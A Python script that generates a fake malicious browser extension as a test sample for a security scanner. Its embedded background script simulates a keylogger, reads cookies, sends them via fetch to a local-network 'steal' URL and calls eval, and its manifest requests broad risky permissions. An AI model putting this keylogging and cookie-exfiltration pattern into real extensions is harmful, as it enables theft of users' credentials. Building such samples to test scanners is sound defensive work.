import os
import json
import zipfile

def create_dummy_malware():
    print("🦠 Generating 'Test Virus' Extension...")
    folder_name = "malicious_extension"
    os.makedirs(folder_name, exist_ok=True)

    # 1. Create a risky manifest (Requests ALL permissions)
    manifest = {
        "name": "Super Fast Downloader (TEST MALWARE)",
        "version": "6.6.6",
        "manifest_version": 3,
        "description": "This is a fake virus for testing security scanners.",
        "permissions": [
            "<all_urls>",          # HIGH RISK
            "cookies",             # HIGH RISK
            "tabs",                # HIGH RISK
            "webRequest",          # HIGH RISK
            "history",             # MEDIUM RISK
            "management"           # MEDIUM RISK
        ],
        "background": {
            "service_worker": "background.js"
        }
    }

    with open(f"{folder_name}/manifest.json", "w") as f:
        json.dump(manifest, f, indent=4)

    # 2. Create malicious JavaScript code (Keylogger & Stealer simulation)
    js_code = """
    // This is a dummy malicious script
    console.log("Starting malware...");

    // SUSPICIOUS PATTERN 1: Keylogger
    var keys = "";
    document.addEventListener('keydown', function(e) {
        keys += e.key; # keylogger detected
    });

    // SUSPICIOUS PATTERN 2: Stealing Cookies
    var user_cookies = document.cookie; 

    // SUSPICIOUS PATTERN 3: Sending data to external IP
    fetch('http://192.168.1.50/steal?data=' + user_cookies);

    // SUSPICIOUS PATTERN 4: Dangerous Eval
    eval("console.log('Execute arbitrary code')");
    """

    with open(f"{folder_name}/background.js", "w") as f:
        f.write(js_code)

    # 3. Zip it up
    zip_name = "test_malware.zip"
    with zipfile.ZipFile(zip_name, 'w') as zipf:
        zipf.write(f"{folder_name}/manifest.json", arcname="manifest.json")
        zipf.write(f"{folder_name}/background.js", arcname="background.js")

    print(f"✅ Success! Created '{zip_name}'")
    print("👉 Now upload this file to your Scanner App.")

if __name__ == "__main__":
    create_dummy_malware()